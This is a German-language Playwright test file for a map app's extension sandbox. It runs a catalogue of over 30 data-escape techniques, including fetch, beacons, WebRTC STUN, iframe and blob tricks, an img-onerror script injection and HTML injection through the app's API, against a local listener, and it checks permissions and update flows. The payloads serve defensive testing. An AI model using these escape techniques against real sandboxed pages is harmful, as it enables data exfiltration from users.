"""Erweiterungen (js/extensions/, js/map/extensions.js) – Ausbruchsversuche und Abläufe, alles im echten Browser:

1. Beschreibungsdatei: Touren und Internet zusammen geht nicht, unbrauchbare Adressen fallen auf
2. Ausbruch: Über 30 Wege, etwas nach draußen zu schicken oder an WMap heranzukommen – ein lauschender Server
   (HTTP, TCP, UDP für WebRTC) darf nichts hören. Gegenprobe: Mit erlaubter Adresse kommt ein Abruf an
3. Brücken der App (WMapAndroid, ipc, __TAURI…) sind weg; lassen sie sich nicht entfernen, startet nichts
4. Rechte: ohne Zustimmung keine Touren, keine fremden Kacheln, keine Kartenbewegung mit Touren, Text bleibt Text
5. Ablauf: GitHub-Adresse → Rechte ansehen → Karte zeigt die Ebene → Reiter ersetzt „Aufgezeichnet“ → umbenennen,
   Löschen fragt → Abschalten
6. Neue Fassung: gleiche Rechte still, mehr Rechte erst nach Zustimmung; Gemerktes ist weg, wenn Internet Touren ablöst

Aufruf: python3 test/extensions.py [http://127.0.0.1:8080/wmap/] [bild.png] – braucht playwright
"""
import json
import socket
import sys
import threading
from playwright.sync_api import sync_playwright

URL = next((a for a in sys.argv[1:] if a.startswith('http')), 'http://127.0.0.1:8080/wmap/')
SHOT = next((a for a in sys.argv[1:] if a.endswith('.png')), None)
PORT = 8123
heard, errs, ok = [], [], True


def check(name, good, info=''):
    global ok
    ok = ok and bool(good)
    print('ok    ' if good else 'FALSCH', name, '' if good else info)


def listen_tcp():
    s = socket.socket()
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(('127.0.0.1', PORT))
    s.listen(50)
    while True:
        c, _ = s.accept()
        c.settimeout(2)
        try:
            heard.append(c.recv(300).decode('latin1').split('\r')[0] or 'TCP')
            c.sendall(b'HTTP/1.1 200 OK\r\naccess-control-allow-origin: *\r\ncontent-length: 1\r\nconnection: close\r\n\r\nx')
        except OSError:
            heard.append('TCP')
        c.close()


def listen_udp():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.bind(('127.0.0.1', PORT))
    while True:
        s.recvfrom(2000)
        heard.append('UDP')


for f in (listen_tcp, listen_udp):
    threading.Thread(target=f, daemon=True).start()

EL = "const add = (tag, o, where = document.body) => { const e = document.createElement(tag); Object.assign(e, o); where.append(e); return e; };"
RTC = "const p = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:%d' }] }); p.createDataChannel('x'); await p.setLocalDescription(await p.createOffer());" % PORT
KIND = "add('iframe', { srcdoc: `%s` }); await new Promise((r) => setTimeout(r, 400));"
OUT = {
    'fetch': "await fetch(U)", 'fetch ohne Antwort': "await fetch(U, { mode: 'no-cors' })", 'XHR': "const x = new XMLHttpRequest(); x.open('GET', U); x.send()",
    'Bild': "new Image().src = U", 'Bild im Dokument': "add('img', { src: U })", 'Hintergrund': "add('style', { textContent: `body { background: url(${U}) }` }, document.head)",
    'CSS-Import': "add('style', { textContent: `@import url(${U});` }, document.head)", 'Schrift': "await new FontFace('x', `url(${U})`).load()",
    'Beacon': "navigator.sendBeacon(U, 'x')", 'WebSocket': "new WebSocket(U.replace('http', 'ws'))", 'EventSource': "new EventSource(U)", 'import': "await import(U)",
    'sich selbst wegschicken': "location.href = U", 'location.replace': "location.replace(U)", 'Seite wegschicken': "top.location.href = U", 'Link': "add('a', { href: U }).click()",
    'Link in neuem Fenster': "add('a', { href: U, target: '_blank' }).click()", 'Link mit ping': "add('a', { href: '#x', ping: U }).click()", 'Fenster öffnen': "open(U)",
    'meta refresh': "add('meta', { httpEquiv: 'refresh', content: `0;url=${U}` }, document.head)", 'Formular': "add('form', { action: U }).submit()", 'Rahmen': "add('iframe', { src: U })",
    'Rahmen mit Bild': KIND % '<img src="${U}">', 'Rahmen mit refresh': KIND % '<meta http-equiv=refresh content="0;url=${U}">', 'Rahmen per blob': "add('iframe', { src: URL.createObjectURL(new Blob([`<img src=\"${U}\">`], { type: 'text/html' })) })",
    'preconnect': "add('link', { rel: 'preconnect', href: U }, document.head)", 'prefetch': "add('link', { rel: 'prefetch', href: U }, document.head)", 'preload': "add('link', { rel: 'preload', as: 'image', href: U }, document.head)",
    'dns-prefetch': "add('link', { rel: 'dns-prefetch', href: U }, document.head)", 'speculation rules': "add('script', { type: 'speculationrules', textContent: JSON.stringify({ prefetch: [{ source: 'list', urls: [U] }] }) }, document.head)",
    'Video': "add('video', { src: U, autoplay: true })", 'Objekt': "add('object', { data: U })", 'Worker': "new Worker(URL.createObjectURL(new Blob([`fetch('${U}')`])))",
    'Skript im Dokument': "document.body.innerHTML = `<img src=x onerror=\"fetch('${U}')\">`", 'eval': "eval('fetch(U)')", 'base': "add('base', { href: U }, document.head); new Image().src = 'x.png'",
    'WebRTC': RTC, 'WebRTC aus einem Rahmen': "const f = add('iframe', {}); const { RTCPeerConnection } = f.contentWindow; " + RTC,
    'WebRTC im Rahmen': KIND.replace('%s', "<script src=\"${URL.createObjectURL(new Blob([`" + RTC.replace('await ', '') + "`], { type: 'text/javascript' }))}\"></script>"),
    'Kacheln über WMap': "await wmap.addLayer({ id: 'x', tiles: U + '/{z}/{x}/{y}.png' })",
    'GeoJSON über WMap': "await wmap.addLayer({ id: 'x', geojson: U })",
    'Quelle als HTML': "await wmap.addLayer({ id: 'x', geojson: { type: 'FeatureCollection', features: [] }, attribution: `<img src=\"${U}\">` })",
    'Meldung als HTML': "await wmap.toast(`<img src=\"${U}\">`)", 'Dialog als HTML': "wmap.showInfo({ title: `<img src=\"${U}\">`, text: `<img src=\"${U}\">`, rows: { [`<img src=\"${U}\">`]: `<img src=\"${U}\">` } })",
    'Menü als HTML': "await wmap.addMenuItem('\"><img src=x>', `<img src=\"${U}\">`, () => {})",
}
NEAR = {'Seite von WMap': "parent.document.body", 'Speicher': "localStorage.x", 'Datenbank': "await new Promise((a, b) => { const r = indexedDB.open('wmap'); r.onsuccess = a; r.onerror = () => b(r.error); })",
        'Cookies': "document.cookie", 'Karte von früher': "wmap.map", 'erfundener Aufruf': "await wmap.constructor.constructor('return 1')()"}

STYLE = {'version': 8, 'sources': {}, 'layers': [{'id': 'background', 'type': 'background', 'paint': {'background-color': '#dfe7da'}}]}
POINT = {'type': 'FeatureCollection', 'features': [{'type': 'Feature', 'properties': {'name': 'Pegel 1'}, 'geometry': {'type': 'Point', 'coordinates': [10, 51]}}]}
RAW = 'https://raw.githubusercontent.com/wer/pegel/HEAD/'
MAP_EXT = """export async function activate(wmap) {
  const r = await fetch('https://pegel.example.de/daten.json');
  await wmap.addLayer({ id: 'pegel', attribution: '© Pegelamt, CC BY 4.0', geojson: await r.json(), onClick: ({ properties }) => wmap.showInfo({ title: properties.name }) });
  wmap.addMenuItem('water', 'Pegel', () => wmap.toast('hallo'));
}"""
TOUR_EXT = """export async function tab(wmap, main) {
  const paint = async () => {
    const list = await wmap.getTours();
    main.innerHTML = `<h2>Meine Jahre</h2>${list.map((x) => `<div class="card"><b>${x.name}</b> <button data-n="${x.id}">um</button> <button data-d="${x.id}">weg</button> <button data-o="${x.id}">auf</button></div>`).join('')}`;
  };
  main.addEventListener('click', async (e) => {
    const { n, d, o } = e.target.dataset;
    if (n) await wmap.renameTour(n, 'Neuer Name');
    if (d) await wmap.deleteTour(d);
    if (o) await wmap.openTour(o);
  });
  wmap.onToursChanged(paint);
  await wmap.storage.set('letzte', (await wmap.getTours())[0].name);
  await paint();
}"""
files = {RAW + 'wmap-plugin.json': json.dumps({'name': 'Pegelstände', 'description': '<b>Wasser</b>', 'version': '1.0', 'internet': ['pegel.example.de']}), RAW + 'main.js': MAP_EXT,
         'https://wer.example/touren/wmap-plugin.json': json.dumps({'name': 'Jahresübersicht', 'operator': 'Wer', 'touren': True, 'reiter': {'name': 'Jahre', 'symbol': 'timeline', 'ersetzt': 'aufgezeichnet'}, 'leiste': {'ausblenden': ['bahn'], 'namen': {'orte': 'Merkliste'}}}),
         'https://wer.example/touren/main.js': TOUR_EXT,
         'https://wer.example/beides/wmap-plugin.json': json.dumps({'name': 'Beides', 'touren': True, 'internet': ['wer.example']}), 'https://wer.example/beides/main.js': 'export function activate() {}',
         'https://pegel.example.de/daten.json': json.dumps(POINT)}


def serve(r):
    u = r.request.url
    if '/bEnd/' in u:
        return r.fulfill(status=200, content_type='application/json', body=json.dumps([0, []]))
    if u.startswith(URL.split('/wmap')[0]) or f':{PORT}' in u:
        return r.continue_()
    head = {'access-control-allow-origin': '*'}
    if u in files:
        return r.fulfill(status=200, headers=head, content_type='text/plain', body=files[u])
    if '/styles/' in u:
        return r.fulfill(status=200, content_type='application/json', headers=head, body=json.dumps(STYLE))
    return r.fulfill(status=204, headers=head)


BOX = """async ({ code, rights, wait = 500 }) => {
  const { startExtension } = await import('./js/map/extensions.js');
  const map = window.testMap ?? null;
  const said = [];
  return new Promise((done) => {
    const end = () => setTimeout(() => { x?.close(); for (const d of document.querySelectorAll('dialog[open]')) d.remove(); done(said.join(' ')); }, wait);
    let x;
    startExtension({ id: 'test', name: 'Test', code, rights, active: true }, { map, addMenu: () => {}, onReady: () => { said.push('lief'); end(); }, onFail: (e) => { said.push('FEHLER ' + e); end(); } }).then((b) => { x = b; });
  });
}"""

with sync_playwright() as p:
    b = p.chromium.launch(args=['--no-sandbox', '--use-gl=angle', '--use-angle=swiftshader', '--enable-unsafe-swiftshader'])

    def page(init=''):
        c = b.new_context(viewport={'width': 420, 'height': 900}, service_workers='block', locale='de-DE')
        c.add_init_script("try { localStorage.setItem('wmap.seen', JSON.stringify({ version: '9.9.9', messages: [] })); localStorage.setItem('wmap.stats.asked', '1') } catch {}" + init)
        g = c.new_page()
        g.on('pageerror', lambda e: None if 'serviceWorker' in str(e) else errs.append(str(e)))  # playwrights eigene Sperre im Kasten
        g.route('**/*', serve)
        return g

    g = page()
    g.goto(URL + 'offline.html')
    r = g.evaluate("""async () => {
      const { readManifest, wantsMore, mustForget } = await import('./js/extensions/rights.js');
      const m = (o) => readManifest({ name: 'x', ...o });
      return { both: m({ touren: true, internet: ['a.de'] }).bad, tours: m({ touren: true }), str: m({ touren: 'ja' }).rights.tours,
        hosts: ['127.0.0.1', 'localhost', '*.a.de', 'a.de/x', "a.de; script-src *", 'app.wuefl.de', 'nas.local', 'a.de:80'].map((h) => m({ internet: [h] }).bad), good: m({ internet: ['https://Tiles.a.de/'] }).rights.internet,
        icon: m({ reiter: { name: 'x', symbol: '"><b>' } }).rights.tab.icon, empty: [null, 5, [], 'x'].map((o) => readManifest(o).bad),
        more: [wantsMore({ internet: ['a.de'] }, { internet: ['a.de', 'b.de'] }), wantsMore({ internet: ['a.de', 'b.de'] }, { internet: ['a.de'] }), wantsMore({}, { tours: true })], forget: mustForget({ tours: true }, { internet: ['a.de'] }) };
    }""")
    check('Beschreibungsdatei', r['both'] == 'both' and r['tours']['bad'] is None and r['tours']['rights']['tours'] is True and r['str'] is False and set(r['hosts']) == {'hosts'} and r['good'] == ['tiles.a.de']
          and r['icon'] == 'extension' and set(r['empty']) == {None} and r['more'] == [True, False, True] and r['forget'], r)

    # 2 · Ausbruch, mit Karte (für die Wege über WMap)
    TESTMAP = """async () => {
      const css = document.createElement('div'); css.style.cssText = 'width:300px;height:300px'; document.body.append(css);
      await import('./js/core/maplibre.js');
      window.testMap = new maplibregl.Map({ container: css, style: STYLE, center: [10, 51], zoom: 8 });
      await new Promise((r) => testMap.once('load', r));
    }"""
    TESTMAP = TESTMAP.replace('STYLE', json.dumps(STYLE))
    g.evaluate(TESTMAP)
    leaks, still = [], []
    for name, code in OUT.items():
        heard.clear()
        src = f"export async function activate(wmap) {{ {EL} const U = 'http://127.0.0.1:{PORT}/geheim'; {code}; }}"
        said = g.evaluate(BOX, {'code': src, 'rights': {'tours': True, 'internet': []}, 'wait': 700 if 'RTC' in name else 250})
        if heard:
            leaks.append((name, list(heard)))
        if 'offline.html' not in g.url:
            leaks.append((name, g.url))
        still.append(said)
    check(f'Ausbruch: {len(OUT)} Wege, nichts kommt an', not leaks, leaks)
    got = {n: g.evaluate(BOX, {'code': f"export async function activate(wmap) {{ {c}; }}", 'rights': {}, 'wait': 10}) for n, c in NEAR.items()}
    check('An WMap heran: nichts geht', all(x.startswith('FEHLER') for x in got.values()), got)
    heard.clear()
    # Gegenprobe: dieselben Wege ohne Kasten – der Server hört wirklich zu
    g.evaluate(f"fetch('http://127.0.0.1:{PORT}/probe').catch(() => {{}})")
    g.evaluate('async () => { ' + RTC + ' }')
    g.wait_for_timeout(700)
    check('Gegenprobe: außerhalb hört der Server beides', 'UDP' in heard and any('probe' in x for x in heard), heard)
    r = g.evaluate(BOX, {'code': "export async function activate() { const r = await fetch('https://pegel.example.de/daten.json'); if ((await r.json()).features.length !== 1) throw 1; }", 'rights': {'internet': ['pegel.example.de']}})
    r2 = g.evaluate(BOX, {'code': "export async function activate() { await fetch('https://anders.example.de/x'); }", 'rights': {'internet': ['pegel.example.de']}})
    check('Erlaubte Adresse geht, eine andere nicht', r == 'lief' and r2.startswith('FEHLER'), (r, r2))

    # 3 · Brücken der App
    see = "export function activate() { const k = ['WMapAndroid', 'WMapCar', 'ipc', '__TAURI__', '__TAURI_INTERNALS__', 'RTCPeerConnection'].filter((x) => x in self); if (k.length) throw new Error(k.join()); }"
    h = page("for (const k of ['WMapAndroid', 'WMapCar', 'ipc', '__TAURI__', '__TAURI_INTERNALS__']) if (top !== self) self[k] = { shareGet: () => 'geheim' };")
    h.goto(URL + 'offline.html')
    r = h.evaluate(BOX, {'code': see, 'rights': {}})
    check('Brücken der App sind im Kasten weg', r == 'lief', r)
    h = page("if (top !== self) Object.defineProperty(self, 'WMapAndroid', { value: {}, configurable: false });")
    h.goto(URL + 'offline.html')
    r = h.evaluate(BOX, {'code': see, 'rights': {}})
    check('Bleibt eine Brücke, startet nichts', 'FEHLER' in r and 'abschotten' in r, r)

    # 4 · Rechte
    ask = lambda code, rights: g.evaluate(BOX, {'code': f"export async function activate(wmap) {{ {code} }}", 'rights': rights})
    r = [ask("await wmap.getTours();", {'internet': ['a.example.de']}), ask("await wmap.deleteTour('x');", {}), ask("await wmap.flyTo({ center: [1, 2] });", {'tours': True}),
         ask("await wmap.addLayer({ id: 'k', tiles: 'https://b.example.de/{z}/{x}/{y}.png' });", {'internet': ['a.example.de']}), ask("await wmap.addLayer({ id: 'k', tiles: 'https://a.example.de/{z}/{x}/{y}.png', attribution: '© A' });", {'tours': True})]
    check('Ohne Recht: abgelehnt', all(x.startswith('FEHLER') for x in r), r)
    r = [ask("await wmap.flyTo({ center: [1, 2] });", {}), ask("await wmap.addLayer({ id: 'k', tiles: 'https://a.example.de/{z}/{x}/{y}.png', attribution: '© A' });", {'internet': ['a.example.de']}), ask("await wmap.getTours(); await wmap.getPlannedTours();", {'tours': True}),
         ask("await wmap.storage.set('a', { b: 1 }); if ((await wmap.storage.get('a')).b !== 1) throw new Error('weg'); const v = await wmap.getView(); if (v.bounds.length !== 4) throw new Error('view');", {})]
    check('Mit Recht: geht', r == ['lief'] * 4, r)

    # 5 · Ablauf
    g = page()
    shots = []

    def shot():
        if SHOT:
            g.wait_for_timeout(400)
            shots.append(SHOT.replace('.png', f'-{len(shots) + 1}.png'))
            g.screenshot(path=shots[-1])

    def add(url):
        g.goto(URL + 'plugins.html')
        g.wait_for_selector('.plug-card')
        g.click('.plug-plus')
        g.click('[data-pick=address]')
        g.fill('.plugin-form [name=url]', url)
        g.locator('dialog .button, dialog button', has_text='Hinzufügen').last.click()

    main = lambda text: g.locator('dialog[open] button', has_text=text).last.click()
    exts = "async () => (await import('./js/map/extensions.js')).extensions.all()"
    add('https://wer.example/beides/wmap-plugin.json')
    g.wait_for_timeout(500)
    check('Touren und Internet zusammen: abgelehnt', g.evaluate(exts) == [], g.evaluate(exts))
    add('https://github.com/wer/pegel')
    g.wait_for_selector('.ext-rights')
    text = g.inner_text('.plug-detail')
    check('GitHub-Adresse: Detail zeigt Adressen und dass Touren zu bleiben', 'pegel.example.de' in text and 'Sieht deine Touren nicht' in text and 'wer (GitHub)' in text and '<b>Wasser</b>' in text, text)
    g.click('[data-act=toggle]')
    g.wait_for_selector('dialog[open] .ext-rights')
    shot()
    main('Aktivieren')
    g.wait_for_timeout(500)
    x = g.evaluate(exts)[0]
    check('Aktiv, Code und Kennung liegen hier', x['active'] and x['code'] == MAP_EXT and len(x['hash']) == 44, x)
    del files[RAW + 'main.js']                                       # läuft aus dem Speicher, nicht aus dem Netz
    g.goto(URL + 'index.html#6/51/10')
    g.wait_for_selector('iframe.ext-box', state='attached', timeout=60000)
    g.wait_for_timeout(1500)
    items = g.evaluate("[...document.querySelectorAll('[role=menuitem]')].map((x) => x.innerText)")
    check('Auf der Karte: Menüpunkt da', any('Pegel' in x for x in items), items)
    files[RAW + 'main.js'] = MAP_EXT

    add('https://wer.example/touren/wmap-plugin.json')
    g.wait_for_selector('.ext-rights')
    g.click('[data-act=toggle]')
    g.wait_for_selector('dialog[open] .ext-rights')
    shot()
    main('Aktivieren')
    g.wait_for_timeout(400)
    g.evaluate("""async () => {
      const [{ tracks }, { shapeOf }] = await Promise.all([import('./js/data/tracks.js'), import('./js/data/store.js')]);
      let start = Date.now() - 20 * 864e5;
      const shape = shapeOf(Array.from({ length: 60 }, (_, i) => [10 + i * 0.001, 51])), times = Array.from({ length: 60 }, (_, i) => i * 20);
      for (const name of ['Runde A', 'Runde B']) { start += 864e5; await tracks.put({ id: name.replace(' ', ''), name, kind: 'rec', profile: 'bike', start, end: start + 118e4, length: 4100, moving: 1180, shape, times }); }
    }""")
    g.goto(URL + 'wege.html')
    f = g.frame_locator('.ext-place iframe')
    f.locator('.card').first.wait_for(timeout=20000)
    tabs = g.evaluate("[...document.querySelectorAll('.ent-tabs a')].map((x) => x.innerText.replace(/\\s+/g, ' ').replace(/^\\S+ /, ''))")
    check('Reiter ersetzt, einer aus, einer umbenannt', any('Jahre' in x for x in tabs) and any('Merkliste' in x for x in tabs) and len(tabs) == 3, tabs)
    check('Darüber steht, von wem er ist', 'Jahresübersicht' in g.inner_text('.ext-by') and 'Wer' in g.inner_text('.ext-by'))
    shot()
    f.locator('[data-n=RundeA]').click()
    f.locator('.card', has_text='Neuer Name').wait_for(timeout=5000)
    names = "async () => (await (await import('./js/data/tracks.js')).tracks.all()).map((x) => x.name).sort()"
    check('Umbenennen geht direkt', g.evaluate(names) == ['Neuer Name', 'Runde B'], g.evaluate(names))
    f.locator('[data-d=RundeB]').click()
    g.wait_for_selector('dialog[open]')
    shot()
    before = g.evaluate(names)
    main('Abbrechen')
    g.wait_for_timeout(300)
    kept = g.evaluate(names)
    f.locator('[data-d=RundeB]').click()
    g.wait_for_selector('dialog[open]')
    main('Löschen')
    g.wait_for_timeout(500)
    check('Löschen erst nach Bestätigung durch WMap', len(before) == 2 and len(kept) == 2 and g.evaluate(names) == ['Neuer Name'], (before, kept, g.evaluate(names)))
    f.locator('[data-o=RundeA]').click()
    g.wait_for_timeout(800)
    check('Tour öffnen: WMap-Seite, Kasten zu', 'id=RundeA' in g.url and g.locator('iframe').count() == 0, g.url)
    g.go_back()
    g.wait_for_selector('.ext-place iframe', timeout=8000)
    check('Zurück: wieder der Reiter', g.locator('.ent-tabs [aria-selected=true]', has_text='Jahre').count() == 1)

    # 6 · Neue Fassungen
    upd = """async (id) => { const [{ extensions }, { checkUpdate }] = await Promise.all([import('./js/map/extensions.js'), import('./js/extensions/manage.js')]);
      const x = (await extensions.all()).find((e) => e.name === id); const r = await checkUpdate(x); return [r, await extensions.get(x.id)]; }"""
    files[RAW + 'main.js'] = MAP_EXT + '\n// neu'
    r, x = g.evaluate(upd, 'Pegelstände')
    a = r == 'taken' and x['code'].endswith('neu') and x['active']
    files[RAW + 'wmap-plugin.json'] = json.dumps({'name': 'Pegelstände', 'internet': ['pegel.example.de', 'mehr.example.de']})
    r, x = g.evaluate(upd, 'Pegelstände')
    check('Gleiche Rechte still, neue Adresse wartet', a and r == 'asks' and x['pending'] and x['rights']['internet'] == ['pegel.example.de'], (a, r))
    files['https://wer.example/touren/wmap-plugin.json'] = json.dumps({'name': 'Jahresübersicht', 'internet': ['wer.example']})
    data = "async (id) => (await (await import('./js/data/db.js')).store('kv').get('extdata:' + id))?.data ?? null"
    r, x = g.evaluate(upd, 'Jahresübersicht')
    had = g.evaluate(data, x['id'])
    g.goto(URL + 'plugins.html?id=x' + x['id'])
    g.click('[data-act=ext-take]')
    g.wait_for_selector('dialog[open]')
    shot()
    main('Übernehmen')
    g.wait_for_timeout(500)
    now = g.evaluate(exts)
    now = next(e for e in now if e['id'] == x['id'])
    check('Internet statt Touren: Gemerktes ist weg', r == 'asks' and had and g.evaluate(data, x['id']) is None and now['rights']['tours'] is False and now['rights']['internet'] == ['wer.example'], (r, had, now['rights']))
    g.evaluate("async (id) => (await import('./js/map/extensions.js')).extensions.patch(id, { rights: { tours: true, internet: [], tab: { name: 'Jahre', icon: 'timeline', replaces: 'wege' }, bar: null } })", x['id'])
    g.goto(URL + 'wege.html')
    g.click('[data-ext=off]')
    g.wait_for_selector('.ent-tabs [data-tab=wege]')
    check('Abschalten: der alte Reiter ist wieder da', g.locator('.wege-table').count() == 1 and g.locator('.ent-tabs a').count() == 4)
    b.close()

check('Keine Fehler auf der Seite', not errs, errs)
if shots:
    print('Bilder:', *shots)
print('ERGEBNIS', 'ok' if ok else 'FALSCH')
sys.exit(0 if ok else 1)
